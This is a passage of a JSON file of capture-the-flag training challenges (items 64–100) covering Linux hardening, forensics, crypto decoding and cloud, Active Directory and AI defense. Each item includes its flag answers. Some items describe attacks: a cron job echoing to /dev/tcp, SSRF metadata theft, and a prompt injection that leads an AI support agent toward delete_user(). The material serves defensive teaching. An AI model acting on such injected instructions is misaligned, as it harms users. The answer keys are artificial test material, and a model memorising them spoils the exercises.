      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Malware & MITRE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Rulebook: Process Injection Mapping",
      "prompt": "[FORENSICS LAB] Query \"/lab/evidence/yara_sigma_soc.txt\" via \"grep T1055 yara_sigma_soc.txt\" and extract the T1055 Process Injection flag!",
      "answers": [
        "fs{mitre_t1055_inj}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep T1055 yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Monitoring unbacked RWX memory pages and cross-process ptrace/OpenProcess calls catches T1055."
    },
    {
      "num": 65,
      "id": "CTF-065",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Malware & MITRE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "SOC Rulebook: Scripting Interpreter Mapping",
      "prompt": "[FORENSICS LAB] Query \"/lab/evidence/yara_sigma_soc.txt\" via \"grep T1059 yara_sigma_soc.txt\" and extract the T1059 Command & Scripting flag!",
      "answers": [
        "fs{mitre_t1059_script}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep T1059 yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Alert immediately whenever web worker processes spawn bash/sh/PowerShell child interpreters."
    },
    {
      "num": 66,
      "id": "CTF-066",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Shadowed Firewall Rule Reordering",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/firewall/nftables.rules\" (\"cat /etc/firewall/nftables.rules\") — Rule 01 shadows Rule 02! Fix the top-down rule order LIVE using \"patch firewall reorder\"!",
      "answers": [
        "fs{fw_shadow_rule01}",
        "fs{patch_fw_reorder}"
      ],
      "actionPatterns": [
        "^patch\\s+firewall\\s+reorder$"
      ],
      "actionExample": "patch firewall reorder",
      "hint": "Step 1: cat /etc/firewall/nftables.rules  |  Step 2: patch firewall reorder",
      "toolHint": "patch",
      "lesson": "Top-down firewalls stop at the first match — always place specific DENY rules above broad ALLOW rules."
    },
    {
      "num": 67,
      "id": "CTF-067",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Kernel Ptrace Scope Hardening",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/sysctl.conf\" (\"cat /etc/sysctl.conf\") — ptrace_scope is 0, allowing sibling processes to dump SSH/browser RAM! Lock it LIVE via \"patch sysctl ptrace_scope=2\"!",
      "answers": [
        "fs{patch_sysctl_ptrace}"
      ],
      "actionPatterns": [
        "^patch\\s+sysctl\\s+(kernel\\.yama\\.)?ptrace_scope=2$"
      ],
      "actionExample": "patch sysctl ptrace_scope=2",
      "hint": "Step 1: cat /etc/sysctl.conf  |  Step 2: patch sysctl ptrace_scope=2",
      "toolHint": "patch",
      "lesson": "Setting kernel.yama.ptrace_scope=2 blocks non-root debugger attachment and memory injection."
    },
    {
      "num": 68,
      "id": "CTF-068",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Kernel Pointer Leak Lock",
      "prompt": "[⚡ LIVE ACTION] In \"/etc/sysctl.conf\", kptr_restrict is 0, exposing /proc/kallsyms kernel addresses! Seal it LIVE via \"patch sysctl kptr_restrict=2\"!",
      "answers": [
        "fs{patch_sysctl_kptr}"
      ],
      "actionPatterns": [
        "^patch\\s+sysctl\\s+(kernel\\.)?kptr_restrict=2$"
      ],
      "actionExample": "patch sysctl kptr_restrict=2",
      "hint": "Execute live command: patch sysctl kptr_restrict=2",
      "toolHint": "patch",
      "lesson": "Setting kernel.kptr_restrict=2 hides raw kernel pointers from unprivileged users, protecting KASLR."
    },
    {
      "num": 69,
      "id": "CTF-069",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Kernel Auditd Immutable Policy Enable",
      "prompt": "[⚡ LIVE ACTION] Lock down Linux syscall monitoring on /etc/passwd, /etc/sudoers, and /etc/cron.d LIVE via \"patch auditd enable\"!",
      "answers": [
        "fs{patch_auditd_enable}"
      ],
      "actionPatterns": [
        "^patch\\s+auditd\\s+enable$"
      ],
      "actionExample": "patch auditd enable",
      "hint": "Execute live command: patch auditd enable",
      "toolHint": "patch",
      "lesson": "Immutable auditd rules create tamper-resistant syscall timelines for courtroom-grade DFIR."
    },
    {
      "num": 70,
      "id": "CTF-070",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "JWT + XOR Chained Token Recovery",
      "prompt": "[CRYPTO LAB] Inspect \"cat auth_jwt.tok\" (Rank 2+). Decode the JWT via \"jwtdec\", extract \"xor_shard\", and decrypt with \"xor 0x3F <xor_shard>\"!",
      "answers": [
        "mirage_key",
        "fs{mirage_key}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat auth_jwt.tok -> jwtdec <tok> -> xor 0x3F <xor_shard>",
      "toolHint": "jwtdec",
      "lesson": "Chained JWT + XOR extraction mirrors real-world obfuscated token & malware config triage."
    },
    {
      "num": 71,
      "id": "CTF-071",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "XOR Alternating-Bit Keystream (0x55)",
      "prompt": "[CRYPTO LAB] Forensic memory slice (XOR key 0x55): \"13 06 2e 1e 10 07 1b 10 19 0a 06 1d 1c 10 19 11 0a 62 64 28\". Decrypt using built-in \"xor 0x55 <hex>\".",
      "answers": [
        "fs{kernel_shield_71}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: xor 0x55 <hex bytes>",
      "toolHint": "xor",
      "lesson": "Byte 0x55 (01010101b) is a classic alternating-bit mask found in firmware and packers."
    },
    {
      "num": 72,
      "id": "CTF-072",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Containers & Cloud",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Docker Socket Escape Remediation",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/Dockerfile\" (\"cat /opt/app/Dockerfile\") — it mounts /var/run/docker.sock as root! Seal this container escape LIVE via \"patch docker remove-sock\"!",
      "answers": [
        "fs{patch_docker_nosock}"
      ],
      "actionPatterns": [
        "^patch\\s+docker\\s+remove-sock$"
      ],
      "actionExample": "patch docker remove-sock",
      "hint": "Step 1: cat /opt/app/Dockerfile  |  Step 2: patch docker remove-sock",
      "toolHint": "patch",
      "lesson": "Never mount /var/run/docker.sock into untrusted containers — it equals instant host root escape."
    },
    {
      "num": 73,
      "id": "CTF-073",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Containers & Cloud",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Container Seccomp-BPF Syscall Filter",
      "prompt": "[⚡ LIVE ACTION] Attach a restricted seccomp-bpf syscall filter to the worker container LIVE via \"patch container seccomp\"!",
      "answers": [
        "fs{patch_container_seccomp}"
      ],
      "actionPatterns": [
        "^patch\\s+container\\s+seccomp$"
      ],
      "actionExample": "patch container seccomp",
      "hint": "Execute live command: patch container seccomp",
      "toolHint": "patch",
      "lesson": "Seccomp-BPF blocks dangerous kernel syscalls (kexec_load, mount, ptrace) inside containers."
    },
    {
      "num": 74,
      "id": "CTF-074",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "CIDR /22 Corporate Supernet Broadcast",
      "prompt": "[NETWORK LAB] Enterprise SOC allocates 10.44.0.0/22. Run \"cidr 10.44.0.0/22\" and submit the exact broadcast IP of this supernet!",
      "answers": [
        "10.44.3.255"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cidr 10.44.0.0/22",
      "toolHint": "cidr",
      "lesson": "A /22 aggregates four contiguous /24 blocks (.0.0 through .3.255 = 1,022 usable hosts)."
    },
    {
      "num": 75,
      "id": "CTF-075",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "DFIR & Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Hidden Base64 Payload Inside Persistence Cron",
      "prompt": "[FORENSICS LAB] Inspect \"/etc/cron.d/sys_health_sync\" via \"cat /etc/cron.d/sys_health_sync\" (or \"cat crontab.bak\") — decode the Base64 token echoed to /dev/tcp using \"b64dec\"!",
      "answers": [
        "fs{cron_persist_4444}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat /etc/cron.d/sys_health_sync -> b64dec RlN7Q1JPTl9QRVJTSVNUXzQ0NDR9",
      "toolHint": "b64dec",
      "lesson": "Inspecting encoded strings inside rogue cron scripts reveals C2 campaign tags and auth tokens."
    },
    {
      "num": 76,
      "id": "CTF-076",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Web & AppSec",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Node.js Prototype Pollution Remediation",
      "prompt": "[⚡ LIVE ACTION] Audit \"/opt/app/merge.js\" (\"cat /opt/app/merge.js\") — recursive JSON merge accepts __proto__! Harden it LIVE via \"patch proto object-create-null\"!",
      "answers": [
        "fs{proto_guard_null}",
        "fs{patch_proto_null}"
      ],
      "actionPatterns": [
        "^patch\\s+proto\\s+object-create-null$"
      ],
      "actionExample": "patch proto object-create-null",
      "hint": "Step 1: cat /opt/app/merge.js  |  Step 2: patch proto object-create-null",
      "toolHint": "patch",
      "lesson": "Reject __proto__/constructor/prototype keys and use Object.create(null) or Map for dynamic dictionaries."
    },
    {
      "num": 77,
      "id": "CTF-077",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Web & Crypto",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live SSH Root Login Hardening",
      "prompt": "[⚡ LIVE ACTION] Audit \"/etc/ssh/sshd_config\" (\"cat /etc/ssh/sshd_config\") — PermitRootLogin is enabled! Disable direct root SSH LIVE via \"patch ssh PermitRootLogin=no\"!",
      "answers": [
        "fs{patch_ssh_noroot}"
      ],
      "actionPatterns": [
        "^patch\\s+ssh\\s+permitrootlogin=no$"
      ],
      "actionExample": "patch ssh PermitRootLogin=no",
      "hint": "Step 1: cat /etc/ssh/sshd_config  |  Step 2: patch ssh PermitRootLogin=no",
      "toolHint": "patch",
      "lesson": "Disabling PermitRootLogin and enforcing key-only Ed25519 authentication hardens SSH dramatically."
    },
    {
      "num": 78,
      "id": "CTF-078",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Cloud Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Cloud IMDSv2 Session Token Enforcement",
      "prompt": "[⚡ LIVE ACTION] Earlier \"curl http://10.10.30.33/fetch?...\" exposed IMDSv1 credentials via GET SSRF! Lock down AWS metadata to IMDSv2 LIVE via \"patch aws imdsv2=required\"!",
      "answers": [
        "fs{patch_aws_imdsv2}"
      ],
      "actionPatterns": [
        "^patch\\s+aws\\s+imdsv2(=required|=on)?$"
      ],
      "actionExample": "patch aws imdsv2=required",
      "hint": "Execute live command: patch aws imdsv2=required",
      "toolHint": "patch",
      "lesson": "Requiring IMDSv2 PUT session tokens + hop-limit=1 stops classic GET SSRF metadata theft."
    },
    {
      "num": 79,
      "id": "CTF-079",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "DFIR & DNS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "DNS Exfil Hex Subdomain Label Decode",
      "prompt": "[FORENSICS LAB] Resolver captured anomalous query: \"46537b444e534341545f37397d.01.sync-check.fs.local\". Decode the leftmost hex label via \"hex2txt\"!",
      "answers": [
        "fs{dnscat_79}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hex2txt <first hex label>",
      "toolHint": "hex2txt",
      "lesson": "Hex-encoded leftmost DNS labels are a textbook signature of covert data exfiltration tunnels."
    },
    {
      "num": 80,
      "id": "CTF-080",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Linux Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Nginx Autoindex Directory Lock",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/nginx/nginx.conf\" — \"autoindex on;\" exposes raw folder listings! Disable it LIVE via \"patch nginx autoindex=off\"!",
      "answers": [
        "fs{patch_nginx_autoindex}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+autoindex=off$"
      ],
      "actionExample": "patch nginx autoindex=off",
      "hint": "Step 1: cat /etc/nginx/nginx.conf  |  Step 2: patch nginx autoindex=off",
      "toolHint": "patch",
      "lesson": "Disabling autoindex and server_tokens hides backup directories and exact software versions."
    },
    {
      "num": 81,
      "id": "CTF-081",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Apex Shard Triple-Cipher Unwrap",
      "prompt": "[CRYPTO LAB] Inspect \"cat apex_shard.enc\" (Rank 3+). Chain 3 built-in offline tools: b64dec -> rev -> atbash to recover the Apex Master Flag!",
      "answers": [
        "apexzero",
        "fs{apexzero}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat apex_shard.enc -> b64dec <shard> -> rev <out> -> atbash <out>",
      "toolHint": "b64dec",
      "lesson": "Layered transformations test disciplined LIFO step-by-step cryptanalysis."
    },
    {
      "num": 82,
      "id": "CTF-082",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Triple-Layer Hex + XOR + Caesar Boss",
      "prompt": "[CRYPTO LAB] Payload was Caesar +3 shifted, XORed with 0x42, and output as hex: \"0b 14 39 11 09 06 13 15 10 12 1d 10 11 14 1d 7a 70 3f\". Invert LIFO (xor 0x42 -> caesar -3)!",
      "answers": [
        "fs{phantom_ops_82}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Reverse order: xor 0x42 <hex> -> caesar -3 <text>",
      "toolHint": "xor",
      "lesson": "Always invert multi-layer crypto pipelines in exact LIFO (Last-In, First-Out) order!"
    },
    {
      "num": 83,
      "id": "CTF-083",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Triple-Layer Base64 + Atbash + Rev Boss",
      "prompt": "[CRYPTO LAB] Intercepted Vault Key -> \"fTM4X0NWS1pfR1pTVkdSU0R7SFU=\". Unwrap Base64 -> Reverse -> Atbash!",
      "answers": [
        "fs{whitehat_apex_83}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b64dec -> rev -> atbash",
      "toolHint": "b64dec",
      "lesson": "Combining encoding + transposition + substitution mirrors real custom loader stages."
    },
    {
      "num": 84,
      "id": "CTF-084",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "PQC & AI Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Post-Quantum Key Exchange Upgrade (ML-KEM)",
      "prompt": "[⚡ LIVE ACTION] Protect TLS sessions against Harvest-Now-Decrypt-Later quantum threats LIVE by upgrading key encapsulation via \"patch pqc ml-kem\"!",
      "answers": [
        "fs{patch_pqc_mlkem}"
      ],
      "actionPatterns": [
        "^patch\\s+pqc\\s+ml-kem$"
      ],
      "actionExample": "patch pqc ml-kem",
      "hint": "Execute live command: patch pqc ml-kem",
      "toolHint": "patch",
      "lesson": "Hybrid X25519MLKEM768 (NIST FIPS 203) protects long-lived encrypted traffic against quantum decryption."
    },
    {
      "num": 85,
      "id": "CTF-085",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "PQC & AI Defense",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live Post-Quantum Signature Upgrade (ML-DSA)",
      "prompt": "[⚡ LIVE ACTION] Upgrade firmware & code-signing certificates to NIST FIPS 204 quantum-resistant signatures LIVE via \"patch pqc ml-dsa\"!",
      "answers": [
        "fs{patch_pqc_mldsa}"
      ],
      "actionPatterns": [
        "^patch\\s+pqc\\s+ml-dsa$"
      ],
      "actionExample": "patch pqc ml-dsa",
      "hint": "Execute live command: patch pqc ml-dsa",
      "toolHint": "patch",
      "lesson": "ML-DSA (FIPS 204) replaces RSA/ECDSA for future-proof software & TLS signing."
    },
    {
      "num": 86,
      "id": "CTF-086",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "AI Security",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live LLM Prompt Injection Schema Guard",
      "prompt": "[⚡ LIVE ACTION] An AI support agent summarized untrusted web text containing hidden delete_user() instructions (OWASP LLM01). Enforce strict tool schema & human-approval guards LIVE via \"patch llm schema-guard\"!",
      "answers": [
        "fs{patch_llm_guard}"
      ],
      "actionPatterns": [
        "^patch\\s+llm\\s+schema-guard$"
      ],
      "actionExample": "patch llm schema-guard",
      "hint": "Execute live command: patch llm schema-guard",
      "toolHint": "patch",
      "lesson": "Never grant an LLM autonomous privileged tool calls over untrusted data without strict schema bounds."
    },
    {
      "num": 87,
      "id": "CTF-087",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "AI Security",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live RAG Knowledge Provenance Signing",
      "prompt": "[⚡ LIVE ACTION] Defend the enterprise RAG vector database against poisoned document injection LIVE via \"patch rag sign-docs\"!",
      "answers": [
        "fs{patch_rag_sign}"
      ],
      "actionPatterns": [
        "^patch\\s+rag\\s+sign-docs$"
      ],
      "actionExample": "patch rag sign-docs",
      "hint": "Execute live command: patch rag sign-docs",
      "toolHint": "patch",
      "lesson": "Document provenance signing + RBAC filtering stops RAG poisoning across enterprise AI."
    },
    {
      "num": 88,
      "id": "CTF-088",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Windows & AD Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Live Kerberoasting PCAP & EVTX Correlation",
      "prompt": "[FORENSICS LAB] Inspect \"pcap kerberos_ad.pcap\" AND \"cat evtx_security.log\" to correlate EventID 4769 RC4 (0x17) TGS requests and capture the exact FS{...} flag!",
      "answers": [
        "fs{krb_rc4_0x17}",
        "fs{kerberoast_4769}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: pcap kerberos_ad.pcap  OR  cat evtx_security.log",
      "toolHint": "pcap",
      "lesson": "Alerting on Event ID 4769 with RC4 encryption (0x17) rapidly exposes Active Directory Kerberoasting."
    },
    {
      "num": 89,
      "id": "CTF-089",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Windows & AD Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "EVTX Lateral Movement Logon Type 10 Hunt",
      "prompt": "[FORENSICS LAB] Search \"/lab/evidence/evtx_security.log\" (\"grep 4624 evtx_security.log\") to trace svc_backup RDP lateral movement and capture its FS{...} flag!",
      "answers": [
        "fs{evtx_4624_rdp}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep 4624 evtx_security.log",
      "toolHint": "grep",
      "lesson": "Correlating Event 4624 Logon Types (3=Network, 10=RDP) exposes lateral movement timelines cleanly."
    },
    {
      "num": 90,
      "id": "CTF-090",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Windows & AD Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live KRBTGT Double-Reset Containment",
      "prompt": "[⚡ LIVE ACTION] Inspect \"grep krbtgt evtx_security.log\" — Golden Ticket forgery detected! Execute the mandatory double KRBTGT password rotation LIVE via \"patch kerberos reset-krbtgt\"!",
      "answers": [
        "fs{krbtgt_twice_reset}",
        "fs{patch_krbtgt}"
      ],
      "actionPatterns": [
        "^patch\\s+kerberos\\s+reset-krbtgt$"
      ],
      "actionExample": "patch kerberos reset-krbtgt",
      "hint": "Step 1: grep krbtgt evtx_security.log  |  Step 2: patch kerberos reset-krbtgt",
      "toolHint": "patch",
      "lesson": "Recovering from Golden Ticket compromise requires resetting krbtgt TWICE separated by ticket lifetime."
    },
    {
      "num": 91,
      "id": "CTF-091",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Network Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live BGP RPKI Route Origin Validation",
      "prompt": "[⚡ LIVE ACTION] Protect autonomous network prefixes against BGP route hijacks LIVE by signing ROAs and enabling ROV via \"patch bgp rpki\"!",
      "answers": [
        "fs{patch_bgp_rpki}"
      ],
      "actionPatterns": [
        "^patch\\s+bgp\\s+rpki$"
      ],
      "actionExample": "patch bgp rpki",
      "hint": "Execute live command: patch bgp rpki",
      "toolHint": "patch",
      "lesson": "RPKI Route Origin Authorizations (ROAs) drop unauthorized BGP prefix announcements automatically."
    },
    {
      "num": 92,
      "id": "CTF-092",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Supply Chain Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live CycloneDX SBOM Generation",
      "prompt": "[⚡ LIVE ACTION] Generate a verifiable Software Bill of Materials across all build dependencies LIVE via \"patch sbom generate\"!",
      "answers": [
        "fs{patch_sbom_gen}"
      ],
      "actionPatterns": [
        "^patch\\s+sbom\\s+generate$"
      ],
      "actionExample": "patch sbom generate",
      "hint": "Execute live command: patch sbom generate",
      "toolHint": "patch",
      "lesson": "Machine-readable CycloneDX/SPDX SBOMs locate vulnerable transitive libraries in seconds."
    },
    {
      "num": 93,
      "id": "CTF-093",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Cloud & K8s Defense",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live Kubernetes etcd Mutual-TLS Lock",
      "prompt": "[⚡ LIVE ACTION] Seal exposed Kubernetes cluster secret store TCP/2379 with mutual TLS + encryption at rest LIVE via \"patch etcd mtls\"!",
      "answers": [
        "fs{patch_etcd_mtls}"
      ],
      "actionPatterns": [
        "^patch\\s+etcd\\s+mtls$"
      ],
      "actionExample": "patch etcd mtls",
      "hint": "Execute live command: patch etcd mtls",
      "toolHint": "patch",
      "lesson": "Always bind etcd to private interfaces, require mTLS client certs, and encrypt Secrets at rest."
    },
    {
      "num": 94,
      "id": "CTF-094",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Supply Chain Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Dependency Confusion Lockfile Pinning",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/package.json\" (\"cat /opt/app/package.json\") — \"internal-auth-helper\": \"^99.0.0\" was hijacked from public npm! Fix it LIVE via \"patch supply-chain pin-lockfile\"!",
      "answers": [
        "fs{dep_confusion_99}",
        "fs{patch_lockfile_pin}"
      ],
      "actionPatterns": [
        "^patch\\s+supply-chain\\s+pin-lockfile$"
      ],
      "actionExample": "patch supply-chain pin-lockfile",
      "hint": "Step 1: cat /opt/app/package.json  |  Step 2: patch supply-chain pin-lockfile",
      "toolHint": "patch",
      "lesson": "Use scoped registries (@org/pkg), private registry pinning, and SHA-512 lockfile integrity hashes."
    },
    {
      "num": 95,
      "id": "CTF-095",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Malware Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "YARA Binary Signature Rule Verification",
      "prompt": "[FORENSICS LAB] Inspect \"/lab/evidence/yara_sigma_soc.txt\" via \"grep YARA yara_sigma_soc.txt\" and submit the exact FS{...} flag embedded in Rule #1!",
      "answers": [
        "fs{yara_elf_rule}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep YARA yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "YARA enables deterministic binary and memory pattern hunting across endpoints and upload gateways."
    },
    {
      "num": 96,
      "id": "CTF-096",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Malware Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Sigma SIEM YAML Detection Verification",
      "prompt": "[FORENSICS LAB] Inspect \"/lab/evidence/yara_sigma_soc.txt\" via \"grep SIGMA yara_sigma_soc.txt\" and submit the exact FS{...} flag embedded in Rule #2!",
      "answers": [
        "fs{sigma_siem_yaml}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: grep SIGMA yara_sigma_soc.txt",
      "toolHint": "grep",
      "lesson": "Sigma writes portable vendor-neutral SIEM detection rules compiling to Splunk, Elastic, and Wazuh."
    },
    {
      "num": 97,
      "id": "CTF-097",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Network Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live HTTP/2 CL.TE Request Smuggling Fix",
      "prompt": "[⚡ LIVE ACTION] Inspect \"pcap http_smuggle.pcap\" — catch the CL.TE desync smuggling GET /admin-flag! Eliminate HTTP/1.1 desync LIVE via \"patch smuggle http2\"!",
      "answers": [
        "fs{clte_http2_fix}",
        "fs{patch_smuggle_h2}"
      ],
      "actionPatterns": [
        "^patch\\s+smuggle\\s+http2$"
      ],
      "actionExample": "patch smuggle http2",
      "hint": "Step 1: pcap http_smuggle.pcap  |  Step 2: patch smuggle http2",
      "toolHint": "patch",
      "lesson": "Running binary-framed HTTP/2 end-to-end and rejecting ambiguous CL+TE headers eliminates smuggling."
    },
    {
      "num": 98,
      "id": "CTF-098",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Cloud Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Cloudflare Authenticated Origin Pulls (mTLS)",
      "prompt": "[⚡ LIVE ACTION] Stop origin-IP WAF bypass attacks by enforcing Cloudflare mTLS client certificates on origin TCP/443 LIVE via \"patch cloudflare aop\"!",
      "answers": [
        "fs{patch_cf_aop}"
      ],
      "actionPatterns": [
        "^patch\\s+cloudflare\\s+aop$"
      ],
      "actionExample": "patch cloudflare aop",
      "hint": "Execute live command: patch cloudflare aop",
      "toolHint": "patch",
      "lesson": "Authenticated Origin Pulls + firewalling TCP/443 strictly to proxy IP ranges defeat origin bypass."
    },
    {
      "num": 99,
      "id": "CTF-099",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Network Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "CIDR /27 Last Usable Host Containment",
      "prompt": "[NETWORK LAB] Ransomware beacon originated at 10.99.240.142/27. Run \"cidr 10.99.240.142/27\" and submit the exact LAST usable host IP (broadcast - 1)!",
      "answers": [
        "10.99.240.158"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cidr 10.99.240.142/27 — subtract 1 from the Broadcast IP (10.99.240.159 -> 10.99.240.158)!",
      "toolHint": "cidr",
      "lesson": "Exact subnet containment halts lateral ransomware spread without knocking adjacent segments offline."
    },
    {
      "num": 100,
      "id": "CTF-100",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "SOC & Crypto",
